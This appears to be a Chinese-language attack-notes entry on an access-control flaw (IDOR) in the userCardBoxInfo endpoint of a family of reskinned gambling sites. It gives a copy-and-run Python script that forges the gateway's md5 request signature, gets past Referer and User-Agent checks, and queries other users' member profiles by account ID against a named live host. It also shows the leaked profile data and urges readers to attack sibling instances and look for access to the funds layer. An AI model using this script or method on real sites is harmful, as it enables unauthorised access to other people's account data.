# am855 换皮盘 /tools/_ajax/userCardBoxInfo：accountId IDOR 的复现形态与"已修复"结论

## 结论先行
- 该 Action **历史上确实**匿名可读他人会员画像（finding#6401，code=success）→ broken access control / IDOR。
- **本轮复测已不可复现**（finding#377，2026-11-09）：同 Action 恒 `{"code":"fail"}`，同站全部资金/会话类 Action 一律 `{"code":"nologin"}`。
- ⇒ am855 系是**逐 Action 挂鉴权**：网关签名 `md5(host+path+wi(key))` 只是第一道门（谁都能算），**第二道会话校验是后补的、按 Action 单独挂**。看懂这点再去打同族其他实例。

## 前置条件（要复核本条时）
1. 目标为 am855 系换皮盘（Vite SPA，注册页 `/register?key=<数字>`，网关 `/tools/_ajax/<Action>`）。
2. 过前端口 openresty 402 门：`Referer: https://<host>:<port>/` + 浏览器 UA（Chrome/130）。缺任一 → 402 / 164B openresty 固定页。
3. 会算签名（详见 kb:id612 / kb:id709）：`encryValue = md5( host + "/tools/_ajax/" + Action + wi(encryKey) )`，`wi: 2→B, 7→G`，`encryKey = Date.now()+随机`，host 只要域名不含协议。
4. 请求体是 **gzip + base64** 封装的 JSON：`{"Action":"userCardBoxInfo","Requirement":{"accountId":<整数>},"encryKey":"<ts+rand>","encryValue":"<md5>"}`。

## 请求形态（Python，照抄改 HOST/acct）
```python
import hashlib, time, random, json, base64, gzip, requests
HOST, PORT = "gtnsfxnv-hf332com.xyz", 6524
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"
def wi(s): return s.replace("2","B").replace("7","G")
def call(action, req):
    key = str(int(time.time()*1000)) + str(random.randint(1000,9999))
    val = hashlib.md5((HOST + "/tools/_ajax/" + action + wi(key)).encode()).hexdigest()
    raw = json.dumps({"Action":action,"Requirement":req,"encryKey":key,"encryValue":val}).encode()
    body = <REDACTED>(gzip.compress(raw))
    r = requests.post(f"https://{HOST}:{PORT}/tools/_ajax/{action}",
        headers={"Referer": f"https://{HOST}:{PORT}/", "User-Agent": UA,
                 "Content-Type":"application/json"},
        data=body, verify=False, timeout=15)
    try: return gzip.decompress(base64.b64decode(r.content)).decode()
    except Exception: return r.text
print(call("userCardBoxInfo", {"accountId": 439523792}))
```
> 注意：用 requests 发 gzip 体时若你不手动加 `Content-Encoding: gzip`，就按上面把**已经 gzip+base64 后的字节**当 data 发（服务端会自己 base64decode+gzipdecompress）。不同换皮实例封装可能略有差异，先抓一条真实浏览器请求对照。

## 判据
- **未修补实例（历史行为）**：`200`（解压后）`{"code":"success","data":{"cardBox":{"accountId":439523792,"loginName":"zx***8","userLevel":"VIP8","levelName":"铂金会员","totalAward":"2532588.698","favorGame":...,"imgName":...}}}` —— 仅凭客户端整数 accountId 拿到他人会员画像（脱敏账号、等级、累计中奖、偏好）。
- **已修补实例（本轮本站）**：`{"code":"fail"}` —— 即 Action 已挂会话校验，匿名不再可读。
- **访问控制边界对照**：`getUserBanlance` / `userWithdrawAvail` / `cache` / `getWithdrawInfo` / `member/getBindUrl` 匿名 → `{"code":"nologin","msg":"未登录访问需登录信息"}`。只要这些回 nologin，就说明会话校验普遍在用，userCardBoxInfo 若也 fail 属同一套修复，不必再试遍历。

## 影响定级
仅会员画像（脱敏 loginName/等级/累计中奖/偏好/头像），**不含余额、出款地址、登录凭证**，故定 low。真正的资金面在 nologin 之后，必须另觅会话（注册/登录链见 kb:id612 后续方向），本条不提供资金越权。

## 失败时的常见原因
- 恒 402：Referer/UA 不对，或 host:port 拼错。严格 `https://<host>:<port>/`。
- 签名被拒（400/服务器内部错误）：host 带了协议/端口、path 少 `/tools/_ajax/`、Action 大小写不一致、wi 替换表照抄了别的站。
- 体封装错：忘了 gzip+base64，或 base64 后又被 requests 二次编码 → 服务端解不开。
- 回 `fail` 但签名没问题：**基本就是该 Action 已补鉴权**（本条本站情形），或 accountId 不存在。换 2~3 个不同 accountId 都 fail 即可判定为"已修"而非"数据错"。